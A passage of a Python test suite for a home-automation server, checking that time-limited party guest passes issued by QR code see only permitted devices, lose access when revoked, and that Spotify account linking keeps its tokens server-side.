    async with house.home("POST", "/api/spotify", json={"action": "create", "id": "home", "name": "Secret"}) as r:
        created = (await r.json())["created"]
    async with house.home("POST", "/api/spotify", json={"action": "select", "list": created}) as r:
        assert (await r.json())["name"] == "Secret"
    async with _guest(house, "POST", "/api/spotify", token, json={}) as response:
        assert response.status == 410 and (await response.json())["error"] == "inactive"
        assert "Secret" not in await response.text()
    async with _guest(house, "GET", "/", token) as response:
        assert response.status == 200


def test_the_printed_qr_is_a_quarter_of_an_a4_page_in_its_middle():
    pdf = qr_pdf("https://casa.example/evento#" + "x" * 43).decode("latin-1")
    assert "/MediaBox [0 0 595.28 841.89]" in pdf
    boxes = [tuple(map(float, m)) for m in re.findall(r"([\d.]+) ([\d.]+) ([\d.]+) ([\d.]+) re", pdf)]
    left, right = min(x for x, *_ in boxes), max(x + w for x, _, w, _ in boxes)
    bottom, top = min(y for _, y, *_ in boxes), max(y + h for _, y, _, h in boxes)
    assert right - left == pytest.approx(595.28 / 4, abs=0.1) and top - bottom == pytest.approx(595.28 / 4, abs=0.1)
    assert (left + right) / 2 == pytest.approx(595.28 / 2, abs=0.1)
    title = float(re.search(r"([\d.]+) Td \(Atalaya\)", pdf).group(1))  # the title's baseline
    assert top < title and abs((title + 16 + bottom) / 2 - 841.89 / 2) < 20  # title and code, in the middle


async def test_a_house_device_that_follows_the_qr_sees_the_guest_page_until_it_leaves(house):
    key = await house.let_in("person.ana")
    now = int(house.access.clock())
    token = await _pass(house, await _party(house, now, now + 3600))
    both = {"Cookie": f"{COOKIE}={key}; {PASS}={token}"}
    async with house.outside("GET", "/evento/qr", cookie=key) as response:
        assert response.status == 200 and response.content_type == "application/pdf"
        assert (await response.read()).startswith(b"%PDF")
    # The pass comes first: the same phone, with the QR's pass, gets what a guest gets.
    async with house.outside("GET", "/evento/qr", headers=both) as response:
        assert response.status == 403
    headers = {"Host": NAME, "Origin": f"https://{NAME}", **both}
    async with house.session.ws_connect(house.public_url + "/api/ws", headers=headers) as ws:
        snapshot = await ws.receive_json()
        assert snapshot["viewer"]["guest"] and snapshot["guest"]["leave"] is True
    async with _guest(house, "POST", "/api/event/leave", token, json={}) as response:
        assert response.status == 200 and not response.cookies[PASS].value
    async with house.outside("GET", "/evento/qr", cookie=key) as response:
        assert response.status == 200


async def test_a_guest_sees_the_map_and_works_only_lights_and_tvs(house):
    now = int(house.access.clock())
    token = await _pass(house, await _party(house, now, now + 3600))
    headers = {"Host": NAME, "Origin": f"https://{NAME}", "Cookie": f"{PASS}={token}"}
    async with house.session.ws_connect(house.public_url + "/api/ws", headers=headers) as ws:
        snapshot = await ws.receive_json()
        assert snapshot["viewer"] == {"address": "127.0.0.1", "person": None, "everyone": False, "guest": True}
        assert snapshot["guest"]["end"] == now + 3600 and "leave" not in snapshot["guest"]
        states = snapshot["states"]
        for domain in ("light.", "climate.", "cover.", "media_player.", "sensor.", "sun."):
            assert any(e.startswith(domain) for e in states), domain
        nobody = ("person.", "device_tracker.", "zone.", "sensor.atalaya_", "automation.", "script.", "todo.")
        assert not any(e.startswith(nobody) for e in states)
        assert "switch.cocina_cafetera" not in states and "binary_sensor.atalaya_alguien_en_casa" not in states
        assert set(snapshot["entities"]) <= set(states)
        # The charts: the history of what they see, and of nothing else.
        reading = next(
            e for e, v in states.items() if e.startswith("sensor.") and v["a"].get("device_class") == "temperature"
        )
        hidden = next(e for e in house.hub.states if e.startswith("sensor.") and e not in states)
        for index, (entity, ok) in enumerate(((reading, True), (hidden, False))):
            await ws.send_json({"type": "history", "id": 50 + index, "entity_ids": [entity], "hours": 24})
            while (answer := await ws.receive_json())["type"] != "result":
                pass
            assert answer["ok"] is ok, (entity, answer)
        assert snapshot["notifications"] == [] and snapshot["presence"] == {"people": {}, "household": None}
        assert "url" not in snapshot["home"]
        assert {item["kind"] for item in snapshot["appliances"]} == {"tv"}
        for kept in ("shopping", "creations", "watched", "wanted", "tracked", "tv_people", "pc", "creators", "radars"):
            assert kept not in snapshot, kept
        light = next(e for e in states if e.startswith("light."))
        tv = snapshot["appliances"][0]["roles"]["media"]
        allowed = [("light", "turn_on", light), ("media_player", "volume_set", tv)]
        refused = [
            ("switch", "turn_on", "switch.cocina_cafetera"),
            ("climate", "turn_off", "climate.calefaccion"),
            ("media_player", "volume_set", "media_player.homepods_salon"),
            ("script", "turn_on", "script.anything"),
        ]
        for index, (domain, service, entity) in enumerate(allowed + refused):
            data = {"volume_level": 0.2} if service == "volume_set" else {}
            message = {"type": "call", "id": index, "domain": domain, "service": service}
            await ws.send_json({**message, "target": {"entity_id": entity}, "data": data})
            while (answer := await ws.receive_json())["type"] != "result":
                assert answer["type"] in ("states", "status", "weather", "floorplan"), answer["type"]
            assert answer["ok"] is (index < len(allowed)), (domain, entity, answer)
        await ws.send_json(
            {"type": "call", "id": 9, "domain": "light", "service": "turn_off", "target": {"area_id": "salon"}}
        )
        while (answer := await ws.receive_json())["type"] != "result":
            pass
        assert not answer["ok"]
        for index, kind in enumerate(("integrations", "dismiss", "location", "boost", "radar")):
            await ws.send_json({"type": kind, "id": 20 + index})
            while (answer := await ws.receive_json())["type"] != "result":
                pass
            assert not answer["ok"] and answer["error"] == "not for guests", kind

        # Ending the party closes the page's connection and the pass with it.
        async def revoke():
            async with house.home("POST", "/api/event", json={"action": "revoke"}) as response:
                assert not (await response.json())["event"]

        # Read the close frame while the server is waiting for our acknowledgement.
        async def receive_close():
            while (message := await ws.receive()).type == aiohttp.WSMsgType.TEXT:
                pass
            assert message.type == aiohttp.WSMsgType.CLOSE and message.data == 4401

        async with asyncio.timeout(3):
            await asyncio.gather(revoke(), receive_close())
    async with _guest(house, "GET", "/", token) as response:
        assert response.status == 302 and response.headers["Location"] == "/evento"
        assert response.cookies[PASS].value == ""
    async with _guest(house, "GET", "/api/health", token) as response:
        assert response.status == 401
    with pytest.raises(aiohttp.WSServerHandshakeError):
        await house.session.ws_connect(house.public_url + "/api/ws", headers=headers)


MAP_FILES = [WEB / "static" / "js" / "views" / "house.js", *sorted((WEB / "static" / "js" / "house3d").glob("*.js"))]


async def test_a_guest_gets_whatever_the_house_map_reads(house):
    """The 3D map keeps changing: what it reads must reach a party guest too (guests.py), or this fails."""
    source = "\n".join(path.read_text() for path in MAP_FILES)
    domains = set(re.findall(r'"([a-z_]+)\.\"', source))
    covered = {prefix.rstrip(".") for prefix in (*MAP_DOMAINS, *MAP_CLASSES)}
    assert domains <= covered, f"the map reads {domains - covered}: add them to guests.MAP_DOMAINS or MAP_CLASSES"
    occupancy = re.search(r"OCCUPANCY = new Set\(\[([^\]]*)\]\)", source)
    assert occupancy, "house.js no longer names OCCUPANCY: keep guests.MAP_CLASSES in step with what it reads"
    assert set(re.findall(r'"(\w+)"', occupancy.group(1))) <= MAP_CLASSES["binary_sensor."]
    model = (WEB / "static" / "js" / "model.js").read_text()
    fields = set(re.findall(r"\bstore\.([a-zA-Z]+)\b(?!\.js)", source + model)) - {"js"}
    now = int(house.access.clock())
    token = await _pass(house, await _party(house, now, now + 3600))
    headers = {"Host": NAME, "Origin": f"https://{NAME}", "Cookie": f"{PASS}={token}"}
    async with house.session.ws_connect(house.public_url + "/api/ws", headers=headers) as ws:
        snapshot = await ws.receive_json()
    keys = {re.sub(r"(?<!^)([A-Z])", r"_\1", field).lower() for field in fields}
    assert keys <= snapshot.keys(), f"the map reads store.{keys - snapshot.keys()}: send it to guests in app.py"
    plan = snapshot["floorplan"]["plan"]
    assert plan["things"] and snapshot["vacuums"]
    shown = {entity for entity in placed(plan) if entity in house.hub.states}
    assert shown and shown <= snapshot["states"].keys(), shown - snapshot["states"].keys()


async def test_a_party_lets_guests_in_only_during_its_hours(house):
    now = int(house.access.clock())
    event = await _party(house, now + 10, now + 20)
    assert not event["active"]
    token = event["url"].split("#")[1]
    async with house.outside("POST", "/api/event/join", json={"token": token}) as response:
        assert (await response.json()) == {"state": "early", "start": now + 10} and PASS not in response.cookies
    async with _guest(house, "GET", "/", token) as response:
        assert response.status == 302  # a token in a cookie before its time is no pass
    house.access.clock = lambda: now + 10
    async with house.outside("POST", "/api/event/join", json={"token": token}) as response:
        assert int(response.cookies[PASS]["max-age"]) == 10
    async with _guest(house, "POST", "/api/spotify", token, json={}) as response:
        assert (await response.json())["remaining"] == 10
    house.access.clock = lambda: now + 20
    for path in ("/", "/api/health"):
        async with _guest(house, "GET", path, token) as response:
            assert response.status in (302, 401), path
    async with house.outside("POST", "/api/event/join", json={"token": token}) as response:
        assert (await response.json())["state"] == "closed" and PASS not in response.cookies
    async with house.outside("POST", "/api/event/join", json={"token": "x" * 43}) as response:
        assert (await response.json())["state"] == "closed"
    async with house.home("POST", "/api/event", json={}) as response:
        assert not (await response.json())["event"]


async def test_the_party_qr_prints_as_a_small_pdf_for_the_house(house):
    async with house.home("GET", "/evento/qr") as response:
        assert response.status == 404
    now = int(house.access.clock())
    event = await _party(house, now, now + 3600)
    async with house.home("GET", "/evento/qr") as response:
        pdf = await response.read()
        assert response.status == 200 and response.headers["Cache-Control"] == "no-store"
        assert response.content_type == "application/pdf" and pdf.startswith(b"%PDF-") and pdf.endswith(b"%%EOF\n")
        assert b"(Atalaya) Tj" in pdf and b" re" in pdf
    nobody = await house.let_in()
    async with house.outside("GET", "/evento/qr", cookie=nobody) as response:
        assert response.status == 403
    owner = await house.let_in("person.ana")
    async with house.outside("GET", "/evento/qr", cookie=owner) as response:
        assert response.status == 200
    async with house.outside("GET", "/evento/qr", cookie=owner, headers={"Sec-Fetch-Site": "cross-site"}) as r:
        assert r.status == 403
    async with house.outside("GET", "/evento/qr") as response:
        assert response.status == 401
    async with house.outside("GET", "/static/gate/event.js") as response:
        assert response.status == 200
    assert event["active"]


async def test_event_and_account_administration_require_identity(house):
    guest = await house.let_in()
    for path in ("/api/event", "/api/spotify/account"):
        async with house.outside("POST", path, cookie=guest, json={}) as response:
            assert response.status == 403
    async with house.outside(
        "POST", "/api/spotify", cookie=guest, json={"action": "play", "id": "home", "person": "person.gerard"}
    ) as response:
        assert response.status == 403
    async with house.home("POST", "/api/spotify/account", json={}) as response:
        assert (await response.json())["redirect"] == f"https://{NAME}/spotify/callback"
    async with house.home(
        "POST", "/api/event", json={"action": "create", "id": "home", "start": 100, "end": 10}
    ) as response:
        assert response.status == 400


@pytest.mark.parametrize("person,allowed", [("person.geraitor", True), ("person.gerard", True), ("person.leo", False)])
async def test_music_moderation_uses_device_identity(house, person, allowed):
    house.hub.states[person] = {"s": "home", "a": {}}
    cookie = await house.let_in(person)
    async with house.outside(
        "POST", "/api/spotify", cookie=cookie, json={"action": "create", "name": "Fiesta", "id": "home"}
    ) as response:
        assert response.status == (200 if allowed else 403)
    async with house.outside("POST", "/api/spotify", cookie=cookie, json={}) as response:
        assert (await response.json())["moderator"] is allowed
    async with house.outside("POST", "/api/spotify/account", cookie=cookie, json={"action": "disconnect"}) as response:
        assert response.status == 403


async def test_public_callback_has_no_device_or_token_and_search_stays_server_side(house, monkeypatch):
    from urllib.parse import parse_qs, urlsplit

    from atalaya_server.spotify_api import SpotifyAPI

    async def play(self, method, url, **kwargs):
        if method == "POST":
            assert kwargs["data"]["redirect_uri"] == f"https://{NAME}/spotify/callback"
            return {"refresh_token": "private-refresh", "access_token": "private-access", "expires_in": 3600}
        assert kwargs["headers"]["Authorization"] == "Bearer private-access"
        assert kwargs["params"]["q"] == "artist"
        return {"tracks": {"items": [{"name": "Song", "id": "a" * 22, "artists": [{"name": "Artist"}]}]}}

    monkeypatch.setattr(SpotifyAPI, "_request", play)
    path = "/api/spotify/account"
    async with house.home("POST", path, json={"action": "connect", "client": "a" * 32}) as response:
        state = parse_qs(urlsplit((await response.json())["url"]).query)["state"][0]
    async with house.outside("GET", f"/spotify/callback?state={state}&code=abc", origin=None) as response:
        assert not response.cookies and "conectado" in await response.text()
    async with house.home("POST", path, json={}) as response:
        assert (await response.json())["connected"] and "private-" not in await response.text()
    async with house.home("POST", "/api/spotify", json={"action": "search", "query": "artist"}) as response:
        assert (await response.json())["results"][0]["name"] == "Song" and "private-" not in await response.text()
    async with house.home("POST", path, json={"action": "disconnect"}) as response:
        assert not (await response.json())["connected"]
